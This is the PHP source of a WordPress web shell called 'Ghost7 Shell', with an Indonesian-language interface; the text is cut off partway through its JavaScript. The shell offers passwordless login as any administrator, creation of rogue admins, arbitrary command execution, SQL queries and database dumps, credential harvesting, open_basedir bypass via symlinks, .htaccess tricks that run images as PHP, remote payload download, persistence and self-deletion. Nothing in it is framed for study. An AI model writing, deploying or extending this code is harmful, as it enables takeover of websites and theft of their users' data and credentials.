<?php
// ===== 1. PING & CONFIG =====
if (isset($_GET['ping'])) { die('Ghost7 v1.0 Active - ' . PHP_VERSION); }
set_time_limit(0);
error_reporting(0); @ini_set('display_errors', 0);

$KEY  = 'abc' . 'exp' . 'ort2' . '025';
$TOK  = hash('sha256', $KEY . '|v1.0');
$VER  = '1.0';
$SELF = __FILE__;

function find_wpc($dir = null, $i = 0) {
    if ($i > 10) return false;
    $dir = $dir ?: __DIR__;
    if (@is_dir($dir . '/wp-content')) return $dir . '/wp-content';
    return find_wpc(dirname($dir), $i + 1);
}
function find_wp($dir = null, $i = 0) {
    if ($i > 10) return false;
    $dir = $dir ?: __DIR__;
    $f = rtrim($dir, '/\\') . '/wp-load.php';
    if (@is_file($f)) return $f;
    return find_wp(dirname($dir), $i + 1);
}

// ===== 2. AGGRESSIVE PURGE =====
$wpc_dir = find_wpc();
if ($wpc_dir) {
    $old_mus = glob($wpc_dir . '/mu-plugins/class-wp-cache-*.php');
    if ($old_mus) { foreach ($old_mus as $f) @unlink($f); }
}

// ===== 3. ROUTING & JSON DECODE =====
$req = array_merge($_GET, $_POST);
if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' && strpos($_SERVER['CONTENT_TYPE'] ?? '', 'json') !== false) {
    $json = json_decode(file_get_contents('php://input'), true);
    if (is_array($json)) { $req = array_merge($req, $json); }
}

$act = $req['a'] ?? '';
$is_ajax = !empty($act);

if (isset($_GET['go']) || isset($_GET['heal']) || isset($_GET['wipe'])) {
    $wpload = find_wp();
    if ($wpload) {
        try { ob_start(); require_once $wpload; ob_end_clean(); } 
        catch (Throwable $e) { die("WP Boot Error: " . $e->getMessage()); }
        
        if (isset($_GET['go'])) {
            $g = $_GET['go'];
            if ($g === '' || $g === 'admin') {
                $l = get_users(['role'=>'administrator','number'=>1,'orderby'=>'ID','order'=>'ASC']);
                if ($l) { wp_clear_auth_cookie(); wp_set_current_user($l[0]->ID); wp_set_auth_cookie($l[0]->ID, true); wp_safe_redirect(admin_url()); exit; }
            } else {
                $t = get_user_by('login', sanitize_user($g));
                if ($t) { wp_clear_auth_cookie(); wp_set_current_user($t->ID); wp_set_auth_cookie($t->ID, true); wp_safe_redirect(admin_url()); exit; }
            }
            die("User not found");
        }
        if (isset($_GET['heal'])) { @delete_option('_cv_' . substr(md5($KEY), 0, 6)); die("Healed."); }
        if (isset($_GET['wipe'])) { 
            $rnd = substr(md5($KEY), 0, 6);
            if (defined('WP_CONTENT_DIR')) @unlink(WP_CONTENT_DIR . '/mu-plugins/class-wp-cache-' . $rnd . '.php');
            @delete_option('_cm_' . $rnd); @delete_option('_cv_' . $rnd);
            @unlink($SELF); die("Wiped."); 
        }
    }
}

// ===== 4. UI =====
if (!$is_ajax && $_SERVER['REQUEST_METHOD'] === 'GET') {
    ?>
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
        <title>Ghost7 Shell</title>
        <style>
            :root { --bg: #0f0f0f; --surface: #1a1a1a; --surface-hover: #262626; --primary: #ff3333; --primary-hover: #cc0000; --text: #e0e0e0; --text-muted: #888; --border: #333; }
            * { box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
            body { background: var(--bg); color: var(--text); margin: 0; font-size: 14px; }
            
            .navbar { position: sticky; top: 0; background: var(--surface); padding: 12px 16px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid var(--border); z-index: 10; }
            .logo { font-weight: 900; color: var(--primary); letter-spacing: 1px; font-size: 18px; font-style: italic; text-shadow: 0 0 10px rgba(255,51,51,0.5); }
            .badge { background: var(--primary); color: #fff; font-size: 10px; padding: 2px 6px; border-radius: 4px; vertical-align: middle; margin-left: 6px; font-style: normal; }
            
            .tabs { display: flex; overflow-x: auto; background: var(--surface); border-bottom: 1px solid var(--border); padding: 0 8px; scrollbar-width: none; }
            .tabs::-webkit-scrollbar { display: none; }
            .tab { flex: 1; padding: 14px 10px; text-align: center; color: var(--text-muted); font-weight: 600; cursor: pointer; border-bottom: 3px solid transparent; white-space: nowrap; font-size: 13px; transition: all 0.2s; }
            .tab.active { color: var(--primary); border-bottom-color: var(--primary); background: rgba(255,51,51,0.05); }
            
            .container { padding: 12px; max-width: 900px; margin: 0 auto; }
            .panel { display: none; animation: fadeIn 0.2s ease; }
            .panel.active { display: block; }
            @keyframes fadeIn { from { opacity: 0; transform: translateY(5px); } to { opacity: 1; transform: translateY(0); } }
            
            .form-group { background: var(--surface); padding: 16px; border-radius: 8px; margin-bottom: 16px; border: 1px solid var(--border); box-shadow: 0 4px 6px rgba(0,0,0,0.3); }
            .form-title { font-size: 13px; color: var(--primary); margin-bottom: 12px; font-weight: 700; text-transform: uppercase; letter-spacing: 0.5px; }
            
            input, textarea, select { width: 100%; background: var(--bg); border: 1px solid var(--border); color: var(--text); padding: 10px 12px; border-radius: 6px; margin-bottom: 10px; font-size: 14px; outline: none; transition: border 0.2s; }
            input:focus, textarea:focus, select:focus { border-color: var(--primary); }
            
            .btn { background: var(--primary); color: white; border: none; padding: 10px 16px; border-radius: 6px; font-weight: 600; cursor: pointer; font-size: 14px; transition: background 0.2s, transform 0.1s; display: inline-flex; align-items: center; justify-content: center; gap: 6px; }
            .btn:active { background: var(--primary-hover); transform: scale(0.98); }
            .btn-outline { background: transparent; border: 1px solid var(--primary); color: var(--primary); }
            .btn-outline:active { background: rgba(255, 51, 51, 0.1); }
            .btn-sm { padding: 6px 10px; font-size: 12px; border-radius: 4px; }
            .btn-full { width: 100%; margin-top: 4px; }
            .btn-tool { width: 100%; text-align: left; padding: 15px; margin-bottom: 10px; background: var(--surface-hover); border: 1px solid var(--border); color: var(--text); border-radius: 8px; font-size: 15px; display: flex; align-items: center; gap: 10px; cursor: pointer; transition: border-color 0.2s; }
            .btn-tool:hover { border-color: var(--primary); }
            .btn-tool b { color: var(--primary); font-size: 16px; display: block; margin-bottom: 2px; }
            .btn-tool span { font-size: 12px; color: var(--text-muted); }
            
            /* RESPONSIVE LIST & BATCH UI */
            .batch-bar { display: flex; gap: 8px; margin-bottom: 12px; background: #222; padding: 10px; border-radius: 6px; border: 1px solid var(--border); align-items: center; flex-wrap: wrap; }
            .batch-bar label { display: flex; align-items: center; gap: 6px; font-weight: bold; cursor: pointer; color: var(--primary); }
            
            .item-list { display: flex; flex-direction: column; gap: 8px; }
            .item-card { background: var(--surface); border: 1px solid var(--border); border-radius: 8px; padding: 12px; display: flex; flex-wrap: wrap; justify-content: space-between; align-items: center; gap: 10px; transition: background 0.2s; }
            .item-card:hover { background: var(--surface-hover); }
            
            .item-info { flex: 1; min-width: 200px; display: flex; align-items: flex-start; gap: 10px; }
            .item-check { margin-top: 4px; width: 18px; height: 18px; cursor: pointer; accent-color: var(--primary); }
            .item-details { flex: 1; }
            
            .item-name { font-weight: 600; word-break: break-all; display: flex; align-items: center; gap: 6px; font-size: 15px; cursor: pointer; }
            .item-name:hover { text-decoration: underline; }
            .item-meta { font-size: 11px; color: var(--text-muted); display: flex; gap: 12px; margin-top: 4px; flex-wrap: wrap; }
            
            .item-actions { display: flex; gap: 6px; flex-wrap: wrap; }
            @media (max-width: 600px) {
                .item-actions { width: 100%; justify-content: flex-start; border-top: 1px solid var(--border); padding-top: 8px; margin-top: 4px; }
            }
            
            /* COLORS */
            .c-green { color: #4caf50 !important; }
            .c-white { color: #e0e0e0 !important; }
            .c-red { color: #ff3333 !important; }
            
            .term { background: #000; border-radius: 6px; padding: 12px; font-family: 'Courier New', monospace; font-size: 13px; color: #00ff00; min-height: 200px; white-space: pre-wrap; word-break: break-all; margin-top: 10px; border: 1px solid #222; box-shadow: inset 0 0 10px #000; }
            #toast { position: fixed; bottom: 20px; left: 50%; transform: translateX(-50%) translateY(100px); background: var(--surface-hover); color: #fff; padding: 12px 24px; border-radius: 8px; font-weight: 600; font-size: 14px; box-shadow: 0 4px 12px rgba(0,0,0,0.5); transition: transform 0.3s ease; z-index: 999; border-left: 4px solid var(--primary); }
            #toast.show { transform: translateX(-50%) translateY(0); }
            .editor-box { display: none; margin-top: 16px; background: var(--surface); padding: 16px; border-radius: 8px; border: 1px solid var(--border); }
            
            .cmd-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(110px, 1fr)); gap: 8px; margin-bottom: 12px; }
            .cmd-grid button { padding: 8px; font-size: 11px; }
            
            #breadcrumb { font-size: 13px; margin-bottom: 12px; word-break: break-all; line-height: 1.5; display: flex; flex-wrap: wrap; align-items: center; gap: 4px; background: var(--surface); padding: 10px; border-radius: 6px; border: 1px solid var(--border); }
            .crumb { color: var(--text-muted); cursor: pointer; text-decoration: none; }
            .crumb:hover { color: var(--primary); text-decoration: underline; }
            .crumb-sep { color: var(--border); }
            .crumb-active { color: var(--primary); font-weight: bold; }
            
            .search-bar { display: flex; gap: 8px; margin-bottom: 12px; flex-wrap: wrap; }
            .search-bar input { flex: 1; min-width: 150px; margin: 0; }
            .search-bar select { width: 160px; margin: 0; }
            
            .modal { display:none; position:fixed; top:0; left:0; width:100%; height:100%; background:rgba(0,0,0,0.8); z-index:9999; justify-content:center; align-items:center; }
            .modal-content { background:var(--surface); padding:20px; border-radius:8px; width:90%; max-width:400px; border:1px solid var(--primary); }
        </style>
    </head>
    <body>

    <div class="navbar">
        <div class="logo">GHOST7 <span class="badge">v1.0</span></div>
    </div>

    <div class="tabs">
        <div class="tab" data-tab="users" onclick="tab('users')">USERS</div>
        <div class="tab" data-tab="files" onclick="tab('files')">FILES</div>
        <div class="tab" data-tab="exec" onclick="tab('exec')">EXEC</div>
        <div class="tab" data-tab="tools" onclick="tab('tools')">TOOLS</div>
        <div class="tab" data-tab="sql" onclick="tab('sql')">SQL</div>
        <div class="tab" data-tab="persist" onclick="tab('persist')">PERSIST</div>
    </div>

    <div class="container">
        <!-- USERS -->
        <div class="panel" id="panel-users">
            <div class="form-group">
                <div class="form-title">Create Administrator</div>
                <input type="text" id="u_name" placeholder="Username">
                <input type="text" id="u_mail" placeholder="Email (optional)">
                <input type="text" id="u_pass" placeholder="Password">
                <button class="btn btn-full" onclick="createAdmin()">Create Admin</button>
            </div>
            
            <div class="search-bar">
                <input type="text" id="u_search" placeholder="Cari username/email..." oninput="loadUsers()">
                <select id="u_role" onchange="loadUsers()">
                    <option value="">Semua Role</option>
                    <option value="administrator">Administrator</option>
                    <option value="editor">Editor</option>
                    <option value="author">Author</option>
                    <option value="contributor">Contributor</option>
                    <option value="subscriber">Subscriber</option>
                    <option value="customer">Customer</option>
                </select>
            </div>

            <div class="item-list" id="users-list">
                <div style="text-align:center;color:#666;padding:20px;">Loading...</div>
            </div>
        </div>

        <!-- FILES -->
        <div class="panel" id="panel-files">
            <div style="display:flex; gap:8px; margin-bottom:12px; flex-wrap:wrap;">
                <button class="btn btn-outline btn-sm" onclick="document.getElementById('file-up').click()">UPLOAD</button>
                <input type="file" id="file-up" style="display:none" onchange="prepareUpload(this)">
                <button class="btn btn-outline btn-sm" onclick="remoteUpload()">UPLOAD VIA URL</button>
                <button class="btn btn-outline btn-sm" onclick="mkDir()">NEW FOLDER</button>
                <button class="btn btn-outline btn-sm" onclick="newFile()">NEW FILE</button>
            </div>
            
            <div class="search-bar">
                <input type="text" id="f_search" placeholder="Cari nama file/folder di sini..." onkeyup="filterFiles()">
            </div>

            <div id="breadcrumb"></div>
            
            <div class="batch-bar">
                <label><input type="checkbox" id="checkAll" onchange="toggleAll(this)"> Semua</label>
                <button class="btn btn-sm btn-outline" onclick="batchDelete()" style="color:#e53935;border-color:#e53935">Hapus</button>
                <button class="btn btn-sm btn-outline" onclick="batchZip()">Zip</button>
                <button class="btn btn-sm btn-outline" onclick="batchAction('copy')">Copy</button>
                <button class="btn btn-sm btn-outline" onclick="batchAction('cut')">Cut</button>
                <button class="btn btn-sm btn-outline" onclick="batchAction('dup')">Duplicate</button>
                <button class="btn btn-sm btn-outline" style="color:#4caf50;border-color:#4caf50;display:none" id="btn-paste" onclick="pasteFiles()">Paste Here</button>
            </div>

            <div class="item-list" id="files-list">
                <div style="text-align:center;color:#666;padding:20px;">Loading...</div>
            </div>

            <div class="editor-box" id="editor-box">
                <div class="form-title" id="ed-file-name" style="color:var(--primary); word-break:break-all;"></div>
                <textarea id="ed-content" rows="12"></textarea>
                <div style="display:flex; gap:10px; margin-top:10px;">
                    <button class="btn" onclick="saveFile()">Save Changes</button>
                    <button class="btn btn-outline" onclick="document.getElementById('editor-box').style.display='none'">Cancel</button>
                </div>
            </div>
        </div>

        <!-- EXEC -->
        <div class="panel" id="panel-exec">
            <div class="form-group">
                <div class="form-title">Command Nirvana</div>
                <div class="cmd-grid">
                    <button class="btn btn-outline btn-sm" onclick="setCmd('ls -la')">ls -la</button>
                    <button class="btn btn-outline btn-sm" onclick="setCmd('whoami && id')">whoami</button>
                    <button class="btn btn-outline btn-sm" onclick="setCmd('uname -a')">uname</button>
                    <button class="btn btn-outline btn-sm" onclick="setCmd('cat /etc/passwd')">passwd</button>
                    <button class="btn btn-outline btn-sm" onclick="setCmd('ps aux')">ps aux</button>
                    <button class="btn btn-outline btn-sm" onclick="setCmd('netstat -tulpn')">netstat</button>
                </div>
                <textarea id="exec-cmd" rows="3" placeholder="Ketik command linux di sini..."></textarea>
                <button class="btn btn-full" onclick="doExec()">Run Command</button>
                <div class="term" id="exec-out">Ready...</div>
            </div>
        </div>

        <!-- TOOLS -->
        <div class="panel" id="panel-tools">
            <div class="form-group">
                <div class="form-title">Ghost7 Elite Tools</div>
                <button class="btn-tool" onclick="runTool('configgrab')">
                    <b>🔍 Config Grabber</b><span>Cari kredensial database otomatis</span>
                </button>
                <button class="btn-tool" onclick="runTool('symlink')">
                    <b>🔗 Symlink Escaper</b><span>Buat symlink ke /etc (bypass open_basedir)</span>
                </button>
                <button class="btn-tool" onclick="runTool('backdoor_scan')">
                    <b>🕵️ Backdoor Scanner</b><span>Scan file PHP berisi eval/base64</span>
                </button>
                <button class="btn-tool" onclick="runTool('htaccess')">
                    <b>🛡️ Shell Bypass</b><span>Buat .htaccess/.user.ini agar .jpg jadi PHP</span>
                </button>
            </div>
            
            <!-- Grep / Search Content Pindah ke Sini -->
            <div class="form-group">
                <div class="form-title">Grep Search (Isi File)</div>
                <div class="search-bar">
                    <input type="text" id="grep_q" placeholder="Cari teks di dalam file...">
                    <button class="btn" onclick="grepFiles()">Cari</button>
                </div>
                <div class="term" id="grep-out" style="color:#ccc">Hasil pencarian...</div>
            </div>
            
            <div class="term" id="tools-out" style="display:none"></div>
        </div>

        <!-- SQL -->
        <div class="panel" id="panel-sql">
            <div class="form-group">
                <div style="display:flex; gap:8px; margin-bottom:8px;">
                    <button class="btn btn-sm" onclick="document.getElementById('sql-q').value='SHOW TABLES;'">Tables</button>
                    <button class="btn btn-sm" onclick="document.getElementById('sql-q').value='SELECT * FROM wp_users;'">Users</button>
                    <button class="btn btn-sm" onclick="dumpDb()">Dump DB (Base64)</button>
                </div>
                <textarea id="sql-q" rows="4" placeholder="SELECT * FROM wp_users LIMIT 5;"></textarea>
                <button class="btn btn-full" onclick="doSql()">Execute Query</button>
                <div class="term" id="sql-out">Ready...</div>
            </div>
        </div>

        <!-- PERSIST -->
        <div class="panel" id="panel-persist">
            <div class="form-group">
                <div class="form-title">Ghost7 Persistence Engine</div>
                <div id="persist-status" style="margin-bottom:16px; font-size:13px; line-height:1.8;"></div>
                <button class="btn btn-full" onclick="forceHeal()" style="margin-bottom:10px;">Force Heal Now</button>
                <button class="btn btn-full btn-outline" onclick="forceWipe()" style="border-color:#d32f2f;color:#d32f2f;">Self-Destruct</button>
            </div>
        </div>
    </div>

    <!-- MODAL REMOTE UPLOAD -->
    <div class="modal" id="modal-remote">
        <div class="modal-content">
            <h3 style="color:var(--primary);margin-top:0">Upload via URL</h3>
            <input type="text" id="remote-url" placeholder="https://example.com/shell.txt">
            <input type="text" id="remote-name" placeholder="Simpan sebagai (misal: wp-cache.php)">
            <div style="display:flex; gap:8px; margin-top:10px;">
                <button class="btn btn-full" onclick="doRemoteUpload()">Download</button>
                <button class="btn btn-outline btn-full" onclick="document.getElementById('modal-remote').style.display='none'">Batal</button>
            </div>
        </div>
    </div>

    <div id="toast">Notification</div>

    <script>
        const TOKEN = "<?php echo trim($TOK); ?>";
        const API_URL = location.pathname;
        
        let currDir = localStorage.getItem('ghost7_last_dir') || "";
        let editTarget = null;
        let clipboard = null; // Buat Copy/Cut
        let cmdHistory = JSON.parse(localStorage.getItem('ghost7_history')) || [];
        let historyIndex = -1;

        function toast(msg) {
            const t = document.getElementById('toast');
            t.textContent = msg; t.classList.add('show');
            setTimeout(() => t.classList.remove('show'), 3000);
        }

        function api(action, data = {}) {
            return new Promise((resolve) => {
                const xhr = new XMLHttpRequest();
                xhr.open("POST", API_URL, true);
                xhr.setRequestHeader("Content-Type", "application/json"); 
                data.a = action;
                data._t = TOKEN;
                xhr.onload = () => {
                    try { resolve(JSON.parse(xhr.responseText)); } 
                    catch(e) { 
                        let clean = xhr.responseText.replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ').trim();
                        resolve({ err: "Fatal: " + clean.substring(0, 150) }); 
                    }
                };
                xhr.send(JSON.stringify(data));
            });
        }

        function tab(id) {
            localStorage.setItem('ghost7_active_tab', id);
            document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
            document.querySelectorAll('.panel').forEach(p => p.classList.remove('active'));
            const btn = document.querySelector(`.tab[data-tab="${id}"]`);
            if(btn) btn.classList.add('active');
            document.getElementById('panel-' + id).classList.add('active');
            
            if(id === 'users') loadUsers();
            if(id === 'files') loadFiles(currDir, false);
            if(id === 'persist') loadPersist();
        }

        window.addEventListener('popstate', function(e) {
            if (e.state && e.state.path !== undefined) {
                loadFiles(e.state.path, false);
            }
        });

        // --- USERS ---
        async function loadUsers() {
            const tb = document.getElementById('users-list');
            const search = document.getElementById('u_search').value;
            const role = document.getElementById('u_role').value;
            
            tb.innerHTML = `<div style="text-align:center;color:#666;padding:20px;">Mencari...</div>`;
            
            const res = await api('users', { search: search, role: role });
            if (res.err) { tb.innerHTML = `<div style="color:red;text-align:center;padding:20px;">${res.err}</div>`; return; }
            
            if (!res.users || res.users.length === 0) {
                tb.innerHTML = `<div style="text-align:center;color:#666;padding:20px;">User tidak ditemukan.</div>`;
                return;
            }

            tb.innerHTML = res.users.map(u => `
                <div class="item-card">
                    <div class="item-info" style="align-items:center;">
                        <div class="item-details">
                            <div class="item-name c-white">👤 ${u.user_login}</div>
                            <div class="item-meta">
                                <span>${u.user_email}</span> • Role: <b style="color:var(--primary)">${res.roles[u.ID] || 'user'}</b>
                            </div>
                        </div>
                    </div>
                    <div class="item-actions">
                        <button class="btn btn-sm" onclick="autoLogin(${u.ID})">Login</button>
                        <button class="btn btn-sm btn-outline" onclick="resetPw(${u.ID})">Reset</button>
                    </div>
                </div>
            `).join('');
        }

        async function createAdmin() {
            const u = document.getElementById('u_name').value;
            const m = document.getElementById('u_mail').value;
            const p = document.getElementById('u_pass').value;
            if (!u || !p) return toast("User & Pass required");
            const res = await api('cadm', { user: u, mail: m, pw: p });
            if (res.ok) { toast(`Admin ${res.u} created!`); document.getElementById('u_name').value = ''; loadUsers(); } 
            else { toast("Error: " + res.err); }
        }

        async function resetPw(id) {
            if (!confirm("Reset password?")) return;
            const res = await api('rpsw', { uid: id });
            if (res.n) { prompt("New Password:", res.n); }
        }

        async function autoLogin(id) {
            toast("Menyiapkan sesi login...");
            const res = await api('alog', { uid: id });
            if (res.url) window.open(res.url, '_blank');
            else toast("Gagal login: " + (res.err || 'Unknown'));
        }

        // --- FILES ---
        function renderBreadcrumb(path) {
            const bc = document.getElementById('breadcrumb');
            bc.innerHTML = '';
            const root = document.createElement('span');
            root.className = 'crumb'; root.textContent = '/';
            root.onclick = () => loadFiles('/', true); bc.appendChild(root);
            if (!path || path === '/') return;

            const parts = path.split('/').filter(p => p.length > 0);
            let currentPath = '';
            parts.forEach((part, index) => {
                const sep = document.createElement('span'); sep.className = 'crumb-sep'; sep.textContent = ' > '; bc.appendChild(sep);
                currentPath += '/' + part;
                const c = document.createElement('span');
                c.className = index === parts.length - 1 ? 'crumb-active' : 'crumb';
                c.textContent = part;
                if (index !== parts.length - 1) {
                    const targetPath = currentPath;
                    c.onclick = () => loadFiles(targetPath, true);
                }
                bc.appendChild(c);
            });
        }

        async function loadFiles(path, pushState = true) {
            if (path === undefined) path = currDir;
            const tb = document.getElementById('files-list');
            document.getElementById('editor-box').style.display = 'none';
            document.getElementById('checkAll').checked = false;
            tb.innerHTML = `<div style="text-align:center;color:#666;padding:20px;">Memuat direktori...</div>`;
            
            const res = await api('fm', { op: 'ls', path: path });
            if (res.err) { tb.innerHTML = `<div style="color:red;text-align:center;padding:20px;">${res.err}</div>`; return; }
            
            currDir = res.p;
            localStorage.setItem('ghost7_last_dir', currDir); 
            renderBreadcrumb(currDir);
            
            // Handle Paste button visibility
            const btnPaste = document.getElementById('btn-paste');
            if(clipboard) btnPaste.style.display = 'inline-block'; else btnPaste.style.display = 'none';

            if (pushState) history.pushState({ path: currDir }, '', '#' + currDir);

            let html = '';
            if (currDir !== '/') {
                const parent = currDir.split('/').slice(0, -1).join('/') || '/';
                html += `<div class="item-card" style="justify-content:flex-start;"><a class="c-white" style="cursor:pointer;font-weight:bold;padding:5px 0;" onclick="loadFiles('${parent}', true)">.. [UP]</a></div>`;
            }
            
            res.i.forEach(f => {
                const full = (res.p.endsWith('/') ? res.p : res.p + '/') + f.n;
                
                let colorClass = 'c-white';
                let icon = '📄';
                
                if (f.d) {
                    if (f.r && f.x && f.w) { colorClass = 'c-green'; }
                    else if (f.r && f.x && !f.w) { colorClass = 'c-white'; }
                    else { colorClass = 'c-red'; }
                    icon = '📁';
                } else {
                    if (f.w) { colorClass = 'c-green'; }
                    else if (f.r) { colorClass = 'c-white'; }
                    else { colorClass = 'c-red'; }
                    if (f.p.startsWith('l')) { icon = '🔗'; colorClass = 'c-white'; }
                    else if (f.p.includes('x')) { icon = '⚙️'; }
                }

                let actions = '';
                if (f.d) {
                    if (colorClass !== 'c-red') actions += `<button class="btn btn-sm btn-outline" onclick="zipFile('${full}')">Zip</button>`;
                    if (f.w) actions += `<button class="btn btn-sm btn-outline" onclick="renameFile('${full}')">Ren</button>`;
                    if (f.w) actions += `<button class="btn btn-sm btn-outline" style="color:#e53935;border-color:#e53935" onclick="deleteFile('${full}')">Del</button>`;
                } else {
                    if (f.r) actions += `<button class="btn btn-sm btn-outline" onclick="editFile('${full}')">Edit</button>`;
                    if (f.r) actions += `<button class="btn btn-sm btn-outline" onclick="downloadFile('${full}')">DL</button>`;
                    if (f.w) actions += `<button class="btn btn-sm btn-outline" onclick="renameFile('${full}')">Ren</button>`;
                    if (f.w) actions += `<button class="btn btn-sm btn-outline" onclick="chmodFile('${full}')">Chm</button>`;
                    if (f.n.endsWith('.zip') && f.r) actions += `<button class="btn btn-sm btn-outline" onclick="unzipFile('${full}')">Unzip</button>`;
                    if (f.w) actions += `<button class="btn btn-sm btn-outline" style="color:#e53935;border-color:#e53935" onclick="deleteFile('${full}')">Del</button>`;
                }

                // Klik nama file -> Edit. Klik nama folder -> Masuk.
                let clickAction = f.d ? `onclick="loadFiles('${full}', true)"` : `onclick="editFile('${full}')"`;

                html += `<div class="item-card">
                    <div class="item-info">
                        <input type="checkbox" class="item-check file-checkbox" value="${full}" data-name="${f.n}">
                        <div class="item-details">
                            <div class="item-name ${colorClass}" ${colorClass !== 'c-red' ? clickAction : ''}>
                                ${icon} ${f.n}
                            </div>
                            <div class="item-meta">
                                <span>${f.d ? 'DIR' : (f.s/1024).toFixed(1)+' KB'}</span>
                                <span class="${colorClass}">${f.p}</span>
                            </div>
                        </div>
                    </div>
                    <div class="item-actions">
                        ${actions}
                    </div>
                </div>`;
            });
            tb.innerHTML = html;
            document.getElementById('f_search').value = ''; // reset search
        }

        function filterFiles() {
            const q = document.getElementById('f_search').value.toLowerCase();
            document.querySelectorAll('.file-checkbox').forEach(cb => {
                const card = cb.closest('.item-card');
                const name = cb.getAttribute('data-name').toLowerCase();
                if (name.includes(q)) card.style.display = 'flex';
                else card.style.display = 'none';
            });
        }

        async function grepFiles() {
            const q = document.getElementById('grep_q').value;
            if (!q) return toast("Masukkan kata kunci");
            const out = document.getElementById('grep-out');
            out.textContent = "Mencari (bisa memakan waktu)...";
            const res = await api('fm', { op: 'grep', q: q, path: currDir });
            if (res.err) return out.textContent = "Error: " + res.err;
            if (res.results.length === 0) return out.textContent = "Tidak ditemukan.";
            
            out.textContent = "Ditemukan di " + res.results.length + " file:\n\n" + res.results.join("\n");
        }

        function toggleAll(source) {
            document.querySelectorAll('.file-checkbox').forEach(cb => cb.checked = source.checked);
        }

        function getSelectedFiles() {
            return Array.from(document.querySelectorAll('.file-checkbox:checked')).map(cb => cb.value);
        }

        async function batchDelete() {
            const files = getSelectedFiles();
            if (files.length === 0) return toast("Pilih file dulu!");
            if (!confirm(`Hapus ${files.length} item terpilih?`)) return;
            
            toast("Menghapus...");
            const res = await api('fm', { op: 'batch_rm', files: files });
            if (res.ok) { toast("Berhasil dihapus!"); loadFiles(currDir, false); }
            else { toast("Gagal: " + res.err); }
        }

        async function batchZip() {
            const files = getSelectedFiles();
            if (files.length === 0) return toast("Pilih file dulu!");
            const zipName = prompt("Nama file zip:", "archive.zip");
            if (!zipName) return;
            
            toast("Meng-zip...");
            const res = await api('fm', { op: 'batch_zip', files: files, name: zipName });
            if (res.ok) { toast("Zip Berhasil!"); loadFiles(currDir, false); }
            else { toast("Gagal: " + res.err); }
        }

        function batchAction(type) {
            const files = getSelectedFiles();
            if (files.length === 0) return toast("Pilih file dulu!");
            clipboard = { type: type, files: files };
            toast(type.toUpperCase() + " Berhasil! Pindah ke folder tujuan dan klik Paste.");
            document.getElementById('btn-paste').style.display = 'inline-block';
        }

        async function pasteFiles() {
            if (!clipboard || clipboard.files.length === 0) return;
            toast("Memproses...");
            const res = await api('fm', { op: 'paste', type: clipboard.type, files: clipboard.files, dir: currDir });
            if (res.ok) { 
                toast("Paste Berhasil!"); 
                clipboard = null; 
                document.getElementById('btn-paste').style.display = 'none';
                loadFiles(currDir, false); 
            } else { toast("Gagal: " + res.err); }
        }

        function prepareUpload(inp) {
            const f = inp.files[0];
            if (!f) return;
            
            let customName = prompt("Simpan sebagai nama apa?", f.name);
            if (!customName) { inp.value = ''; return; }

            if (f.size < 1024 * 1024) {
                toast("Upload file kecil...");
                const rd = new FileReader();
                rd.onload = async () => {
                    const res = await api('fm', { op: 'upraw', dir: currDir, name: customName, data: rd.result.split(',')[1] });
                    if (res.ok) { toast("Upload Sukses!"); inp.value = ''; loadFiles(currDir, false); }
                    else { toast("Error: " + (res.e||'Unknown')); }
                };
                rd.readAsDataURL(f);
            } else {
                toast("File besar, memecah data...");
                const rd = new FileReader();
                rd.onload = async () => {
                    const b64 = rd.result.split(',')[1];
                    const chunkSize = 500 * 1024; 
                    const totalChunks = Math.ceil(b64.length / chunkSize);
                    const cid = Math.random().toString(36).substring(2, 10);
                    
                    for (let i = 0; i < totalChunks; i++) {
                        const chunk = b64.slice(i * chunkSize, (i + 1) * chunkSize);
                        const res = await api('fm', { op: 'chunkup', cid: cid, idx: i, total: totalChunks, dir: currDir, name: customName, data: chunk });
                        if (!res.ok) { toast("Gagal chunk " + i); return; }
                        toast(`Uploading ${i+1}/${totalChunks}...`);
                    }
                    toast("Upload Sukses!");
                    inp.value = '';
                    loadFiles(currDir, false);
                };
                rd.readAsDataURL(f);
            }
        }

        function remoteUpload() {
            document.getElementById('modal-remote').style.display = 'flex';
        }

        async function doRemoteUpload() {
            const url = document.getElementById('remote-url').value;
            const name = document.getElementById('remote-name').value || url.split('/').pop();
            if (!url) return toast("URL kosong");
            
            toast("Mendownload...");
            const res = await api('fm', { op: 'remote_up', dir: currDir, url: url, name: name });
            if (res.ok) {
                toast("Remote Upload Sukses!");
                document.getElementById('modal-remote').style.display = 'none';
                loadFiles(currDir, false);
            } else { toast("Gagal: " + res.err); }
        }

        // --- FILE ACTIONS ---
        async function editFile(f) {
            const res = await api('fm', { op: 'read', f: f });
            if (res.c !== undefined) {
                editTarget = f;
                document.getElementById('ed-file-name').textContent = "Editing: " + f;
                document.getElementById('ed-content').value = res.c;
                document.getElementById('editor-box').style.display = 'block';
                document.getElementById('editor-box').scrollIntoView({behavior: 'smooth'});
            } else { toast("Gagal baca file"); }
        }

        async function saveFile() {
            if (!editTarget) return;
            const d = document.getElementById('ed-content').value;
            const res = await api('fm', { op: 'write', f: editTarget, d: d });
            if (res.ok) { toast("File disimpan!"); document.getElementById('editor-box').style.display = 'none'; loadFiles(currDir, false); } 
            else { toast("Gagal simpan"); }
        }

        async function deleteFile(f) {
            if (!confirm("Hapus " + f + "?")) return;
            const res = await api('fm', { op: 'rm', f: f });
            if (res.ok) { toast("Dihapus"); loadFiles(currDir, false); } else toast("Gagal hapus");
        }

        async function renameFile(f) {
            const newName = prompt("Rename ke:", f.split('/').pop());
            if (!newName) return;
            const res = await api('fm', { op: 'rename', old: f, new: currDir + '/' + newName });
            if (res.ok) { toast("Berhasil rename"); loadFiles(currDir, false); } else toast("Gagal rename");
        }

        async function chmodFile(f) {
            const mode = prompt("Masukkan CHMOD (misal: 0755):", "0755");
            if (!mode) return;
            const res = await api('fm', { op: 'chmod', file: f, mode: mode });
            if (res.ok) toast("CHMOD Berhasil"); else toast("Gagal chmod");
            loadFiles(currDir, false);
        }

        function downloadFile(f) {
            const xhr = new XMLHttpRequest();
            xhr.open("POST", API_URL, true);
            xhr.responseType = "blob";
